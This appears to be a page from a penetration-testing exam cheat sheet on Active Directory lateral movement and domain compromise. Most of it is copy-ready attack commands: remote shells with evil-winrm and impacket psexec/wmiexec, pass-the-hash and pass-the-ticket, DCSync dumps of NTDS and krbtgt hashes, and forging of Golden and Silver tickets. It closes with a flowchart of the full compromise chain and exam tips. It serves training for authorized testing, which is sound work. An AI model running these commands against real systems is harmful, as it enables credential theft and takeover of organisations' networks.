# Active Directory — lateral movement & domain compromise

[← Back to index](../README.md)

> Once you have a privileged credential (plaintext, NT hash, or ticket), move host to host and ultimately dump the domain. **Pivoting may be required** to reach internal AD hosts — see [tunneling](../pivoting/tunneling-pivoting.md).

## Get a shell on a host (with creds or hash)

```bash
# interactive
evil-winrm -i $IP -u $USER -p $PASS                 # WinRM
evil-winrm -i $IP -u $USER -H $NTHASH               # pass-the-hash
impacket-psexec $DOMAIN/$USER:$PASS@$IP             # SYSTEM (noisy, drops a service)
impacket-wmiexec $DOMAIN/$USER:$PASS@$IP            # quieter, semi-interactive
impacket-smbexec / impacket-atexec ...              # alternatives
netexec smb $IP -u $USER -p $PASS -x "whoami"       # one-off command / spray
```

## Pass-the-Hash (no plaintext needed)

```bash
netexec smb $IP -u $USER -H $NTHASH
impacket-psexec -hashes :$NTHASH $DOMAIN/$USER@$IP
evil-winrm -i $IP -u $USER -H $NTHASH
xfreerdp /u:$USER /pth:$NTHASH /v:$IP
```

## Over-Pass-the-Hash / Pass-the-Ticket (Kerberos)

```bash
# request a TGT from an NT hash, then use the ticket
impacket-getTGT $DOMAIN/$USER -hashes :$NTHASH
export KRB5CCNAME=$USER.ccache
impacket-psexec -k -no-pass $DOMAIN/$USER@dc01.$DOMAIN
# (clock skew? sync: sudo ntpdate $DC   or   sudo rdate -n $DC)
```

## Dump domain hashes — DCSync (needs DA or Replication rights)

```bash
impacket-secretsdump $DOMAIN/$USER:$PASS@$DC                 # full NTDS via DRSUAPI
impacket-secretsdump -hashes :$NTHASH $DOMAIN/$USER@$DC
netexec smb $DC -u $USER -p $PASS --ntds                     # dump NTDS.dit
# target one account:
impacket-secretsdump $DOMAIN/$USER:$PASS@$DC -just-dc-user Administrator
```
The `krbtgt` hash from here → **Golden Ticket** (full persistence).

## Golden / Silver tickets

```bash
# Golden (needs krbtgt hash + domain SID) -> forge any user/DA
impacket-ticketer -nthash $KRBTGT_HASH -domain-sid $SID -domain $DOMAIN Administrator
export KRB5CCNAME=Administrator.ccache ; impacket-psexec -k -no-pass $DOMAIN/Administrator@dc01.$DOMAIN
# Silver (service account hash) -> forge a TGS for one service on one host
impacket-ticketer -nthash $SVC_HASH -domain-sid $SID -domain $DOMAIN -spn cifs/host.$DOMAIN Administrator
```

## The full chain

```mermaid
flowchart TD
  A["foothold host"] --> B["local privesc -> SYSTEM"]
  B --> C["secretsdump / mimikatz -> local + cached creds"]
  C --> D["validate creds across AD hosts"]
  D --> E{"admin on another host?"}
  E -->|yes| F["psexec/wmiexec/evil-winrm -> that host"]
  F --> C
  E -->|reached DC admin| G["DCSync -> krbtgt + Administrator"]
  G --> H["Golden Ticket / full domain compromise -> proof.txt on DC"]
```

## Exam tips

- Grab `proof.txt`/`local.txt` on **every** AD host as you go — points are 10/10/20 along the chain.
- Keep a creds table: user → NT hash → where it's admin. Re-spray after every dump.
- Clock skew breaks Kerberos (`KRB_AP_ERR_SKEW`) — sync time to the DC before ticket attacks.
- Prefer manual impacket/evil-winrm over Metasploit here — your one MSF use won't cover three chained hosts.
